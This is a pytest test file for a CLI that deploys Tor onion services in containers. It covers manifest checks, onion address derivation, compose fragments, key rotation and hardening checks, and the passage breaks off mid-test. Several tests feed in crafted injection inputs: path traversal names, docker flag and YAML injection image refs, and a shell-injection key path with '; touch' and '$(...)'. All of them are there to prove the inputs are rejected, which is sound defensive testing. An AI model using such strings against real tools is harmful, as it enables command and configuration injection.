"""Host unit tests for scripts/hiddenforge (the machine contract) and manifest.json.

These run on the host with no container and no docker: the CLI is stdlib-only and
side-effect free until a subcommand actually writes something. The property under
test is the machine contract itself - stable JSON field names, exit codes, name
validation (names become directories), and Tor v3 address derivation against a
real mkp224o-generated vector.
"""
import subprocess
import json
import os
import shlex
import shutil
import stat
import sys
from pathlib import Path

import pytest

from loader import repo_root

REPO = repo_root(__file__)
CLI_PATH = REPO / "scripts" / "hiddenforge"
VANITY_PATH = REPO / "reference" / "vanity.py"


def _load(path: Path, name: str):
    """Load a file without the bytecode cache (see tests/loader.py)."""
    from loader import load_file
    return load_file(path, name)


@pytest.fixture(scope="module")
def hf():
    return _load(CLI_PATH, "hf_cli")


@pytest.fixture(autouse=True)
def _no_real_engine(hf, monkeypatch):
    """No test here talks to a real container engine. The engines are asked through
    hf._run; a test that needs an answer sets its own fake over this one."""
    real = hf._run
    monkeypatch.setattr(hf, "_run", lambda cmd, **kw: (
        subprocess.CompletedProcess(cmd, 127, "", f"{cmd[0]}: not available in tests")
        if cmd and cmd[0] in ("docker", "podman") else real(cmd, **kw)))


@pytest.fixture(scope="module")
def vanity():
    return _load(VANITY_PATH, "hf_vanity")


# A real mkp224o-generated key pair. mkp224o wrote both the 64-byte tagged
# public-key file and the hostname file; deriving the address from the key with
# our own SHA3-256 implementation must reproduce mkp224o's hostname. This is an
# independent cross-check of the derivation, not a self-consistency check.
VECTOR_PUB_HEX = "04c6e8afdf77a1f03511d419b92f1c25de8de2d596973b6ecbeef24c9b0271f2"
VECTOR_ONION = "atdorl67o6q7anir2qm3sly4expi3ywvs2ltw3wl53zezgycohzi2zqd.onion"
PUBLIC_TAG = b"== ed25519v1-public: type0 =="


# ─────────────────────────────────────────────────────────────────────────────
# manifest.json == build_manifest()
# ─────────────────────────────────────────────────────────────────────────────

def test_manifest_file_matches_cli(hf):
    on_disk = json.loads((REPO / "manifest.json").read_text())
    assert on_disk == hf.build_manifest(), (
        "manifest.json drifted from build_manifest(); regenerate it"
    )


def test_manifest_required_contract_fields(hf):
    m = hf.build_manifest()
    for key in ("name", "version", "contract_version", "image", "env", "ports",
                "volumes", "health", "address", "key", "exit_codes", "networks",
                "commands"):
        assert key in m, f"manifest missing {key!r}"
    assert m["name"] == "hiddenforge"
    assert m["address"]["command"].startswith("hiddenforge show")
    assert m["health"]["ready_field"] == "ready"
    assert m["volumes"][0]["contains"] == ["keys", "address"]
    assert m["address"]["file"].endswith("/hostname")
    assert m["key"]["secret"]["mode"] == "0600"


def test_manifest_commands_match_the_registered_parser(hf):
    """The manifest's command list must be the parser's, not a hand-kept copy."""
    manifest = hf.build_manifest()
    assert manifest["commands"], "manifest declares no commands"
    assert manifest["commands"] == hf._registered_commands()
    for cmd in ("setup", "show", "vanity", "verify-image", "sbom"):
        assert cmd in manifest["commands"]


def test_check_manifest_script_detects_drift(hf, monkeypatch):
    """scripts/check_manifest.py must fail when the file and code disagree.

    Acceptance for the CI step that used to only parse the JSON: in sync it
    exits 0, and a stale manifest is reported rather than accepted.
    """
    import importlib.machinery
    import importlib.util
    loader = importlib.machinery.SourceFileLoader(
        "check_manifest", str(REPO / "scripts" / "check_manifest.py"))
    spec = importlib.util.spec_from_loader("check_manifest", loader)
    cm = importlib.util.module_from_spec(spec)
    loader.exec_module(cm)

    assert cm.main() == 0   # the repo is in sync right now

    stale = dict(hf.build_manifest())
    stale["version"] = "0.0.0-not-the-code"

    class _StaleCli:
        def build_manifest(self):
            return stale

    monkeypatch.setattr(cm, "load_cli", _StaleCli)
    assert cm.main() == 1


def test_coverage_summary_emits_number(hf, tmp_path, monkeypatch, capsys):
    """The coverage figure comes from a generated file, not prose."""
    import json as _json
    cs = _load(REPO / "scripts" / "coverage_summary.py", "coverage_summary")
    src = tmp_path / "coverage.json"
    src.write_text(_json.dumps({"totals": {"percent_covered": 57.934}}))
    monkeypatch.chdir(tmp_path)
    assert cs.main([str(src)]) == 0
    assert (tmp_path / "coverage.txt").read_text() == "coverage: 57.93%\n"
    assert "coverage: 57.93%" in capsys.readouterr().out


def test_version_json(hf, capsys):
    rc = hf.main(["version", "--json"])
    assert rc == 0
    doc = json.loads(capsys.readouterr().out)
    assert doc["name"] == "hiddenforge"
    assert doc["contract_version"] == hf.CONTRACT_VERSION
    assert doc["ok"] is True and doc["exit_code"] == 0


def test_info_json_is_manifest(hf, capsys):
    rc = hf.main(["info", "--json"])
    assert rc == 0
    assert json.loads(capsys.readouterr().out) == hf.build_manifest()


# ─────────────────────────────────────────────────────────────────────────────
# Address derivation
# ─────────────────────────────────────────────────────────────────────────────

def test_derive_onion_matches_mkp224o_vector(hf):
    pub = bytes.fromhex(VECTOR_PUB_HEX)
    assert hf.derive_onion(pub) == VECTOR_ONION


def test_derive_onion_rejects_wrong_length(hf):
    with pytest.raises(ValueError):
        hf.derive_onion(b"too short")


def test_read_pubkey_accepts_tagged_and_bare(hf, tmp_path):
    pub = bytes.fromhex(VECTOR_PUB_HEX)
    tagged = tmp_path / "tagged"
    tagged.write_bytes(PUBLIC_TAG + b"\x00" * (32 - len(PUBLIC_TAG) - 3 + 3) + pub)
    # Tag is exactly 32 bytes: 29 visible + 3 NUL.
    tagged.write_bytes(PUBLIC_TAG.ljust(32, b"\x00") + pub)
    bare = tmp_path / "bare"
    bare.write_bytes(pub)
    assert hf.read_pubkey(tagged) == pub
    assert hf.read_pubkey(bare) == pub


def test_read_pubkey_refuses_symlink(hf, tmp_path):
    pub = bytes.fromhex(VECTOR_PUB_HEX)
    real = tmp_path / "real"
    real.write_bytes(pub)
    link = tmp_path / "link"
    link.symlink_to(real)
    with pytest.raises(OSError):
        hf.read_pubkey(link)


# ─────────────────────────────────────────────────────────────────────────────
# Name validation (names become directories)
# ─────────────────────────────────────────────────────────────────────────────

@pytest.mark.parametrize("good", ["app", "my-app", "a", "a" * 63, "app1"])
def test_validate_name_accepts(hf, good):
    assert hf.validate_name(good) == good


@pytest.mark.parametrize("bad", [
    "../evil", "a/b", "App", "app_name", "-app", "", "a" * 64, "app\n", "..", ".",
    "app\x00x", "wéb",
])
def test_validate_name_rejects_traversal_and_junk(hf, bad):
    with pytest.raises(ValueError):
        hf.validate_name(bad)


@pytest.mark.parametrize("good", [
    "sambent.dev/sam/hiddenforge:latest",
    "nginx:alpine",
    "alpine:3.23.5@sha256:" + "a" * 64,
    "docker.io/library/nginx:1.27",
])
def test_validate_image_ref_accepts(hf, good):
    assert hf.validate_image_ref(good) == good


@pytest.mark.parametrize("bad", [
    "--privileged",          # would be parsed by `docker run` as a FLAG
    "-v",                    # same
    "--volume=/:/host",      # same
    "img\n    privileged: true",  # YAML injection into compose.service.yml
    "img\n",
    "img:tag extra",
    "",
    " img",
    "img\tx",
    "img;",
])
def test_validate_image_ref_rejects_flag_and_yaml_injection(hf, bad):
    with pytest.raises(ValueError):
        hf.validate_image_ref(bad)


def test_setup_rejects_image_yaml_injection(hf, tmp_path, capsys):
    rc = hf.main(["setup", "--backend", "web:80",
                  "--image", "img\n    privileged: true",
                  "-o", str(tmp_path), "--json"])
    assert rc == hf.EXIT_USAGE


# ─────────────────────────────────────────────────────────────────────────────
# address_for / show
# ─────────────────────────────────────────────────────────────────────────────

def _write_service(keys: Path, name: str, pub_hex: str, onion: str | None,
                   dirmode=0o700):
    d = keys / name
    d.mkdir(parents=True)
    os.chmod(d, dirmode)
    pub = bytes.fromhex(pub_hex)
    (d / "hs_ed25519_public_key").write_bytes(PUBLIC_TAG.ljust(32, b"\x00") + pub)
    os.chmod(d / "hs_ed25519_public_key", 0o600)
    (d / "hs_ed25519_secret_key").write_bytes(b"\x00" * 96)
    os.chmod(d / "hs_ed25519_secret_key", 0o600)
    if onion:
        (d / "hostname").write_text(onion + "\n")
    return d


def test_address_for_from_hostname(hf, tmp_path):
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    entry = hf.address_for(tmp_path, "app")
    assert entry["onion"] == VECTOR_ONION
    assert entry["source"] == "hostname"
    assert entry["key_path"].endswith("hs_ed25519_secret_key")


def test_address_for_derives_when_hostname_absent(hf, tmp_path):
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, None)
    entry = hf.address_for(tmp_path, "app")
    assert entry["onion"] == VECTOR_ONION
    assert entry["source"] == "derived"


def test_address_for_uses_published_file(hf, tmp_path):
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, None)
    (tmp_path / "app.onion").write_text(VECTOR_ONION + "\n")
    os.chmod(tmp_path / "app.onion", 0o644)
    entry = hf.address_for(tmp_path, "app")
    assert entry["onion"] == VECTOR_ONION
    assert entry["source"] == "published"


def test_show_json_single_object(hf, tmp_path, capsys):
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    rc = hf.main(["show", "--keys", str(tmp_path), "--name", "app", "--json"])
    assert rc == 0
    doc = json.loads(capsys.readouterr().out)
    # Contract required exactly these three fields (plus extras).
    assert doc["onion"] == VECTOR_ONION
    assert doc["name"] == "app"
    assert doc["key_path"].endswith("hs_ed25519_secret_key")
    assert doc["ok"] is True


def test_show_missing_address_exits_4(hf, tmp_path, capsys):
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, None)
    # Remove the pubkey too, so nothing can be derived.
    (tmp_path / "app" / "hs_ed25519_public_key").unlink()
    rc = hf.main(["show", "--keys", str(tmp_path), "--name", "app", "--json"])
    assert rc == hf.EXIT_NOT_READY
    doc = json.loads(capsys.readouterr().out)
    assert doc["onion"] is None


def test_show_unknown_name_exit_4(hf, tmp_path, capsys):
    rc = hf.main(["show", "--keys", str(tmp_path), "--name", "ghost", "--json"])
    assert rc == hf.EXIT_NOT_READY


# ─────────────────────────────────────────────────────────────────────────────
# setup emitter
# ─────────────────────────────────────────────────────────────────────────────

def test_setup_emits_mergeable_fragment(hf, tmp_path, capsys):
    rc = hf.main(["setup", "--backend", "web:80", "--name", "blog",
                  "--keys", "./tor-keys", "-o", str(tmp_path), "--json"])
    assert rc == 0
    desc = json.loads(capsys.readouterr().out)
    assert desc["ok"] is True
    assert desc["env_var"] == "BLOG_TOR_SERVICE_HOSTS"
    assert desc["env_value"] == "80:web:80"
    frag = (tmp_path / "compose.service.yml").read_text()
    for needle in ("tor-internal", "tor-external", "cap_drop: [ALL]",
                   "no-new-privileges:true", "read_only: true",
                   "BLOG_TOR_SERVICE_HOSTS", "healthcheck",
                   "./tor-keys:/var/lib/tor/hidden_service"):
        assert needle in frag, f"fragment missing {needle!r}"
    assert (tmp_path / "deploy.sh").exists()
    assert (tmp_path / "README.txt").exists()
    assert (tmp_path / "hiddenforge.json").exists()
    # deploy.sh must be executable.
    assert os.stat(tmp_path / "deploy.sh").st_mode & stat.S_IXUSR


def test_setup_multi_service_form(hf, tmp_path, capsys):
    rc = hf.main(["setup", "--services", "blog:80:web:80", "--name", "ignored",
                  "-o", str(tmp_path), "--json"])
    assert rc == 0
    desc = json.loads(capsys.readouterr().out)
    assert desc["name"] == "blog"
    assert desc["env_value"] == "80:web:80"


def test_setup_descriptor_onion_port_is_the_mapping_port(hf, tmp_path, capsys):
    """`onion_port` used to echo --onion-port (default 80) even when a --service
    mapping carried its own port, so the descriptor named a port nothing served."""
    rc = hf.main(["setup", "--service", "app:8080:web:80", "--onion-port", "9",
                  "-o", str(tmp_path), "--json"])
    assert rc == 0
    desc = json.loads(capsys.readouterr().out)
    assert desc["env_value"] == "8080:web:80"
    assert desc["onion_port"] == 8080
    assert json.loads((tmp_path / "hiddenforge.json").read_text())["onion_port"] == 8080


def test_setup_ip_backend_omits_depends_on(hf, tmp_path, capsys):
    """An IP-literal backend must not emit `depends_on: [<ip>]`.

    That produces `service "tor" depends on undefined service "172.17.0.2"` and
    makes `docker compose config` reject the whole project.
    """
    rc = hf.main(["setup", "--backend", "172.17.0.2:80", "--name", "ipapp",
                  "-o", str(tmp_path), "--json"])
    assert rc == 0
    capsys.readouterr()
    frag = (tmp_path / "compose.service.yml").read_text()
    assert "depends_on" not in frag
    assert "IPAPP_TOR_SERVICE_HOSTS" in frag


def test_setup_service_backend_emits_depends_on(hf, tmp_path, capsys):
    assert hf.main(["setup", "--backend", "web:80", "--name", "blog",
                    "-o", str(tmp_path), "--json"]) == 0
    capsys.readouterr()
    frag = (tmp_path / "compose.service.yml").read_text()
    assert "depends_on" in frag and "- web" in frag


def test_rewrite_key_paths_rewrites_every_field(hf, tmp_path):
    """Regression: address_path/public_key_path used to be left as /keys/...

    The host consumer would then be handed container paths that do not exist on
    its filesystem.
    """
    doc = {
        "key_path": "/keys/app/hs_ed25519_secret_key",
        "key_dir": "/keys/app",
        "address_path": "/keys/app/hostname",
        "public_key_path": "/keys/app/hs_ed25519_public_key",
        "archived": "/keys/app.replaced-1700000000",
        "onion": "x.onion",
    }
    out = hf._rewrite_key_paths(doc, tmp_path)
    for field in ("key_path", "key_dir", "address_path", "public_key_path", "archived"):
        assert out[field].startswith(str(tmp_path)), field
        assert "/keys/" not in out[field], field
    assert out["onion"] == "x.onion"


def test_setup_requires_backend_non_interactive(hf, tmp_path, capsys, monkeypatch):
    monkeypatch.setattr(sys, "stdin", type("S", (), {"isatty": lambda self: False})())
    rc = hf.main(["setup", "-o", str(tmp_path), "--json", "--non-interactive"])
    assert rc == hf.EXIT_USAGE
    doc = json.loads(capsys.readouterr().out)
    assert doc["ok"] is False


def test_setup_rejects_bad_backend(hf, tmp_path, capsys):
    rc = hf.main(["setup", "--backend", "web", "-o", str(tmp_path), "--json"])
    assert rc == hf.EXIT_USAGE


def test_setup_multi_service_merges_and_emits(hf, tmp_path, capsys):
    rc = hf.main(["setup", "--service", "blog:80:web:80",
                  "--service", "blog:443:web:443",
                  "--service", "tips:80:tips:8080",
                  "-o", str(tmp_path), "--json"])
    assert rc == 0
    desc = json.loads(capsys.readouterr().out)
    assert [s["name"] for s in desc["services"]] == ["blog", "tips"]
    blog = next(s for s in desc["services"] if s["name"] == "blog")
    assert blog["env_value"] == "80:web:80,443:web:443"
    frag = (tmp_path / "compose.service.yml").read_text()
    # Values must be joined strings, not a Python list repr.
    assert 'BLOG_TOR_SERVICE_HOSTS: "80:web:80,443:web:443"' in frag
    assert 'TIPS_TOR_SERVICE_HOSTS: "80:tips:8080"' in frag
    assert "- tips" in frag and "- web" in frag


def test_setup_refuses_without_force_and_overwrites_with_it(hf, tmp_path, capsys):
    assert hf.main(["setup", "--backend", "web:80", "-o", str(tmp_path),
                    "--json"]) == 0
    capsys.readouterr()
    rc = hf.main(["setup", "--backend", "web:80", "-o", str(tmp_path), "--json"])
    assert rc == hf.EXIT_USAGE
    assert "force" in json.loads(capsys.readouterr().out)["error"]
    assert hf.main(["setup", "--backend", "web:80", "-o", str(tmp_path),
                    "--force", "--json"]) == 0


def test_setup_podman_runtime_omits_apparmor(hf, tmp_path, capsys):
    assert hf.main(["setup", "--backend", "web:80", "--runtime", "podman",
                    "-o", str(tmp_path), "--json"]) == 0
    frag = (tmp_path / "compose.service.yml").read_text()
    assert "apparmor" not in frag
    # Podman rejects the Docker-only tmpfs options; the entrypoint chowns
    # /var/lib/tor itself, so they must not be emitted for podman.
    assert "uid=100" not in frag and "mode=0700" not in frag
    sh = (tmp_path / "deploy.sh").read_text()
    # Compose v2 on the Podman socket first (it applies every limit), then
    # podman-compose as the fallback.
    assert sh.index('export DOCKER_HOST="unix://$SOCK"') < sh.index("COMPOSE=podman-compose")
    assert '"$COMPOSE" -f "$BASE" -f compose.service.yml up -d' in sh


@pytest.mark.parametrize("runtime, has_healthcheck", [("docker", True), ("podman", False)])
def test_only_the_docker_fragment_carries_a_healthcheck(hf, tmp_path, capsys,
                                                        runtime, has_healthcheck):
    """Rootless Podman 4.9 never restarts a container that has a healthcheck when
    no systemd user manager is reachable (measured on Ubuntu 24.04), and the
    restart is how the container follows a moved backend or recovers from a dead
    Tor. `disable: true` is no answer: Docker Compose on the Podman socket sends
    it as test [NONE], which Podman 4.9 still treats as a healthcheck."""
    import yaml
    assert hf.main(["setup", "--backend", "web:80", "--runtime", runtime,
                    "-o", str(tmp_path), "--json"]) == 0
    capsys.readouterr()
    frag = yaml.safe_load((tmp_path / "compose.service.yml").read_text())
    (svc,) = frag["services"].values()
    assert ("healthcheck" in svc) is has_healthcheck
    # Podman restarts only `always` containers after a reboot (measured).
    assert svc["restart"] == ("always" if runtime == "podman" else "unless-stopped")


def test_the_shipped_podman_file_declares_no_healthcheck():
    """Same reason as the fragment. The Docker file keeps its healthcheck: Docker
    restarts a container that has one (measured)."""
    import yaml
    podman = yaml.safe_load((REPO / "podman-compose.yml").read_text())
    docker = yaml.safe_load((REPO / "docker-compose.yml").read_text())
    assert "healthcheck" not in podman["services"]["tor"]
    assert "healthcheck" in docker["services"]["tor"]


def test_podman_services_come_back_after_a_reboot():
    """podman-restart.service starts only restart-policy=always containers.
    Measured with a real reboot on Ubuntu 24.04: unless-stopped stayed Exited,
    always came back ready with the same address."""
    import yaml
    podman = yaml.safe_load((REPO / "podman-compose.yml").read_text())
    docker = yaml.safe_load((REPO / "docker-compose.yml").read_text())
    assert {n: s["restart"] for n, s in podman["services"].items()} == {
        "tor": "always", "web": "always"}
    assert {n: s["restart"] for n, s in docker["services"].items()} == {
        "tor": "unless-stopped", "web": "unless-stopped"}


def test_a_crafted_key_path_is_printed_by_deploy_sh_never_run(hf, tmp_path, capsys):
    """The status hint put the shell-quoted path inside an echo's double quotes;
    a path holding `"` closed them. Measured: --keys 'k"; touch X; echo "' made
    deploy.sh run `touch X`. Found by the fuzz target."""
    marker = tmp_path / "INJECTED"
    marker2 = tmp_path / "INJ2"
    keys = f'k"; touch {marker}; echo "\'$(touch {marker2})'
    out = tmp_path / "out"
    assert hf.main(["setup", "--backend", "web:80", "--keys", keys, "-o", str(out),
                    "--json"]) == 0
    capsys.readouterr()
    script = (out / "deploy.sh").read_text()
    line = next(ln for ln in script.splitlines() if "status --container" in ln)
    proc = subprocess.run(["bash", "-c", line], capture_output=True, text=True, timeout=10)
    assert proc.returncode == 0
    assert not marker.exists() and not marker2.exists()
    # Printed as a command the operator can paste: the path comes back whole.
    assert shlex.split(proc.stdout)[-1] == keys


def test_setup_rejects_bad_name(hf, tmp_path, capsys):
    rc = hf.main(["setup", "--backend", "web:80", "--name", "../evil",
                  "-o", str(tmp_path), "--json"])
    assert rc == hf.EXIT_USAGE


# ─────────────────────────────────────────────────────────────────────────────
# doctor --keys-only
# ─────────────────────────────────────────────────────────────────────────────

def test_doctor_keys_only_passes_on_good_modes(hf, tmp_path, capsys):
    os.chmod(tmp_path, 0o700)
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    rc = hf.main(["doctor", "--keys-only", "--keys", str(tmp_path), "--json"])
    assert rc == 0
    doc = json.loads(capsys.readouterr().out)
    assert doc["ok"] is True and doc["failures"] == []


def test_doctor_keys_only_flags_loose_dir(hf, tmp_path, capsys):
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION, dirmode=0o755)
    rc = hf.main(["doctor", "--keys-only", "--keys", str(tmp_path), "--json"])
    assert rc == hf.EXIT_FAIL
    doc = json.loads(capsys.readouterr().out)
    assert any("0700" in f for f in doc["failures"])


def test_doctor_keys_only_flags_loose_secret(hf, tmp_path, capsys):
    d = _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    os.chmod(d / "hs_ed25519_secret_key", 0o644)
    rc = hf.main(["doctor", "--keys-only", "--keys", str(tmp_path), "--json"])
    assert rc == hf.EXIT_FAIL
    doc = json.loads(capsys.readouterr().out)
    assert any("0600" in f for f in doc["failures"])


# ─────────────────────────────────────────────────────────────────────────────
# rotate
# ─────────────────────────────────────────────────────────────────────────────

def test_rotate_requires_confirm(hf, tmp_path, capsys):
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    rc = hf.main(["rotate", "--keys", str(tmp_path), "--json"])
    assert rc == hf.EXIT_USAGE
    assert (tmp_path / "app").is_dir(), "identity must survive a refused rotate"


def test_rotate_archives_identity(hf, tmp_path, capsys):
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    rc = hf.main(["rotate", "--keys", str(tmp_path), "--confirm", "ROTATE", "--json"])
    assert rc == 0
    doc = json.loads(capsys.readouterr().out)
    archived = Path(doc["archived"])
    assert archived.is_dir() and (archived / "app").is_dir()
    assert tmp_path.is_dir() and not (tmp_path / "app").exists()


def test_rotate_keeps_the_key_directory_mode(hf, tmp_path, capsys):
    """A host-owned key volume is 0751 so the container's tor user can enter it;
    the recreated directory must not come back as 0700."""
    keys = tmp_path / "keys"
    (keys / "svc").mkdir(parents=True)
    (keys / "svc" / "hostname").write_text("x.onion\n")
    os.chmod(keys, 0o751)  # noqa: S103 - what the container sets
    rc = hf.main(["rotate", "--keys", str(keys), "--confirm", "ROTATE", "--json"])
    capsys.readouterr()
    assert rc == 0
    assert stat.S_IMODE(os.stat(keys).st_mode) == 0o751


def test_rotate_on_a_mount_point_archives_the_contents(hf, tmp_path, capsys,
                                                       monkeypatch):
    """The image's own `rotate` targets its bind mount, and renaming a mount
    point fails with EBUSY -- measured: it could never rotate from inside the
    container. On a mount point the entries move into .rotated-<epoch> instead."""
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    (tmp_path / "app.onion").write_text(VECTOR_ONION + "\n")
    monkeypatch.setattr(hf.os.path, "ismount", lambda p: Path(p) == tmp_path)
    rc = hf.main(["rotate", "--keys", str(tmp_path), "--confirm", "ROTATE", "--json"])
    doc = json.loads(capsys.readouterr().out)
    assert rc == 0, doc
    archived = Path(doc["archived"])
    assert archived.parent == tmp_path and archived.name.startswith(".rotated-")
    assert (archived / "app" / "hostname").exists() and (archived / "app.onion").exists()
    assert sorted(p.name for p in tmp_path.iterdir()) == [archived.name]
    assert sorted(doc["moved"]) == ["app", "app.onion"]


def test_a_second_rotation_does_not_swallow_the_first_archive(hf, tmp_path, capsys,
                                                             monkeypatch):
    monkeypatch.setattr(hf.os.path, "ismount", lambda p: Path(p) == tmp_path)
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    assert hf.main(["rotate", "--keys", str(tmp_path), "--confirm", "ROTATE", "--json"]) == 0
    first = Path(json.loads(capsys.readouterr().out)["archived"])
    _write_service(tmp_path, "app", VECTOR_PUB_HEX, VECTOR_ONION)
    assert hf.main(["rotate", "--keys", str(tmp_path), "--confirm", "ROTATE", "--json"]) == 0
    second = Path(json.loads(capsys.readouterr().out)["archived"])
    assert first != second and first.is_dir() and (first / "app").is_dir()
    assert not (second / first.name).exists()


def test_rotate_refuses_whole_when_a_directory_cannot_be_moved(hf, tmp_path, capsys,
                                                               monkeypatch):
    """Moving a directory to a new parent needs write permission on it; a
    tor-owned service directory seen from the host has none. Checked for every
    entry first, so nothing is left half-rotated."""
    if os.geteuid() == 0:
        pytest.skip("root bypasses directory permissions")
    monkeypatch.setattr(hf.os.path, "ismount", lambda p: Path(p) == tmp_path)
    _write_service(tmp_path, "aaa", VECTOR_PUB_HEX, VECTOR_ONION)
    _write_service(tmp_path, "zzz", VECTOR_PUB_HEX, VECTOR_ONION)
    os.chmod(tmp_path / "zzz", 0o555)  # noqa: S103 - a directory its owner cannot write
    try:
        rc = hf.main(["rotate", "--keys", str(tmp_path), "--confirm", "ROTATE", "--json"])
    finally:
        os.chmod(tmp_path / "zzz", 0o700)
    doc = json.loads(capsys.readouterr().out)
    assert rc == hf.EXIT_FAIL and "nothing was rotated" in doc["error"]
    assert sorted(p.name for p in tmp_path.iterdir()) == ["aaa", "zzz"]


# ─────────────────────────────────────────────────────────────────────────────
# doctor: torrc hardening directives
# ─────────────────────────────────────────────────────────────────────────────

def _fake_inspect():
    return {
        "HostConfig": {
            "CapDrop": ["ALL"],
            "CapAdd": ["CHOWN", "DAC_OVERRIDE", "FOWNER", "SETUID", "SETGID"],
            "SecurityOpt": ["no-new-privileges:true", "apparmor=docker-default"],
            "ReadonlyRootfs": True,
            "PidsLimit": 256,
            "Memory": 536870912,
            "MemorySwap": 536870912,
            "LogConfig": {"Type": "none"},
            "Dns": ["127.0.0.1"],
            "RestartPolicy": {"Name": "unless-stopped"},
        },
        "NetworkSettings": {"Ports": {}},
        "AppArmorProfile": "docker-default",
        "State": {"Running": True},
    }


@pytest.mark.parametrize("value,expected", [
    ("256", 256), (256, 256), ("0", 0), ("", None), ("not-a-number", None), (None, None),
])
def test_as_int_tolerates_engine_junk(hf, value, expected):
    assert hf._as_int(value) == expected


@pytest.mark.parametrize("pids_limit", [None, "", "not-a-number", 0, 256, "512"])
def test_doctor_tolerates_bad_engine_values(hf, tmp_path, capsys, monkeypatch, pids_limit):
    """A junk PidsLimit must produce a verdict, not a traceback."""
    os.chmod(tmp_path, 0o700)
    info = _fake_inspect()
    if pids_limit is None:
        info["HostConfig"].pop("PidsLimit", None)
    else:
        info["HostConfig"]["PidsLimit"] = pids_limit
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (info, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_inspect", lambda c: {})

    rc = hf.main(["doctor", "--container", "tor", "--keys", str(tmp_path), "--json"])
    assert rc in (0, 1)
    doc = json.loads(capsys.readouterr().out)
    check = next(c for c in doc["checks"] if c["check"].startswith("process count"))
    assert check["ok"] is (pids_limit in (256, "512"))


@pytest.mark.parametrize("dns, ok", [
    (["127.0.0.1"], True), (["::1"], True), (["127.0.0.53", "127.0.0.1"], True),
    ([], False), (None, False), (["1.1.1.1"], False), (["127.0.0.1", "9.9.9.9"], False),
    (["not-an-address"], False),
])
def test_doctor_warns_when_dns_can_leave_the_container(hf, tmp_path, capsys,
                                                       monkeypatch, dns, ok):
    """Measured on Docker and Podman: without a loopback DNS server, a name the
    engine cannot answer -- a backend that is down -- goes to the host's upstream
    DNS every 30 seconds, in step with the onion's outage."""
    os.chmod(tmp_path, 0o700)
    info = _fake_inspect()
    info["HostConfig"]["Dns"] = dns
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (info, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    hf.main(["doctor", "--container", "tor", "--keys", str(tmp_path), "--json"])
    doc = json.loads(capsys.readouterr().out)
    check = next(c for c in doc["checks"] if c["check"] == "no DNS query leaves the container")
    assert check["ok"] is ok
    assert check["severity"] == "warn"


def _apparmor_check(hf, monkeypatch, capsys, tmp_path, *, cli, server, podman_info,
                    profile, podman_installed=True):
    """Run doctor with mocked engine answers; return the AppArmor check and the verdict.

    cli: the command that is run (docker or podman); server: the engine that
    answers it. A Docker CLI pointed at Podman's socket reports Podman's server
    components yet still lists `name=apparmor` in its SecurityOptions."""
    os.chmod(tmp_path, 0o700)
    info = _fake_inspect()
    info["AppArmorProfile"] = profile
    info["HostConfig"]["SecurityOpt"] = ["no-new-privileges:true"] + (
        ["apparmor=" + profile] if profile else [])
    monkeypatch.setattr(hf, "_docker_inspect", lambda c: (info, None))
    monkeypatch.setattr(hf, "_resolve_container", lambda c: "cid")
    monkeypatch.setattr(hf, "_inspect", lambda c: {})
    monkeypatch.setattr(hf, "_engine", lambda: cli)
    monkeypatch.setattr(hf.shutil, "which",
                        lambda n: f"/usr/bin/{n}" if n != "podman" or podman_installed else None)
    asked = []

    def run(cmd, **kw):
        asked.append(cmd)
        if cmd[1:3] == ["version", "--format"]:
            comp = "Podman Engine" if server == "podman" else "Engine"
            return subprocess.CompletedProcess(cmd, 0, json.dumps([{"Name": comp}]), "")
        if cmd[:2] == ["podman", "info"]:
            return subprocess.CompletedProcess(cmd, 0, podman_info + "\n", "")
        if cmd[1] == "info":     # docker info, and Podman's compatible answer to it
            return subprocess.CompletedProcess(
                cmd, 0, '["name=apparmor","name=seccomp,profile=builtin"]', "")
        return subprocess.CompletedProcess(cmd, 1, "", "")

    monkeypatch.setattr(hf, "_run", run)
    rc = hf.main(["doctor", "--container", "tor", "--keys", str(tmp_path), "--json"])
    doc = json.loads(capsys.readouterr().out)
    check = next(c for c in doc["checks"] if c["check"] == "AppArmor profile is applied")
    return check, rc, asked


def test_doctor_apparmor_podman_without_apparmor_passes(hf, monkeypatch, capsys, tmp_path):
    """A Docker CLI on Podman's socket says apparmor; podman info says it is off,
    and the generated Podman file names no profile. That stack must pass."""
    check, _rc, asked = _apparmor_check(hf, monkeypatch, capsys, tmp_path, cli="docker",
                                        server="podman", podman_info="false", profile="")
    assert check["ok"] is True and "podman info" in check["detail"]
    assert ["podman", "info", "--format", "{{.Host.Security.AppArmorEnabled}}"] in asked


def test_doctor_apparmor_podman_with_apparmor_still_requires_a_profile(
        hf, monkeypatch, capsys, tmp_path):
    check, rc, _ = _apparmor_check(hf, monkeypatch, capsys, tmp_path, cli="docker",
                                   server="podman", podman_info="true", profile="")
    assert check["ok"] is False and check["severity"] == "fail" and rc == hf.EXIT_FAIL
    check, _, _ = _apparmor_check(hf, monkeypatch, capsys, tmp_path, cli="docker",
                                  server="podman", podman_info="true",
                                  profile="containers-default-4.9.3")
    assert check["ok"] is True


def test_doctor_apparmor_podman_cli_is_asked_directly(hf, monkeypatch, capsys, tmp_path):
    check, _, asked = _apparmor_check(hf, monkeypatch, capsys, tmp_path, cli="podman",
                                      server="podman", podman_info="false", profile="")
    assert check["ok"] is True
    assert not any(c[1:3] == ["version", "--format"] for c in asked)


def test_doctor_apparmor_docker_engine_still_requires_a_profile(
        hf, monkeypatch, capsys, tmp_path):
    check, rc, _ = _apparmor_check(hf, monkeypatch, capsys, tmp_path, cli="docker",
                                   server="docker", podman_info="false", profile="")
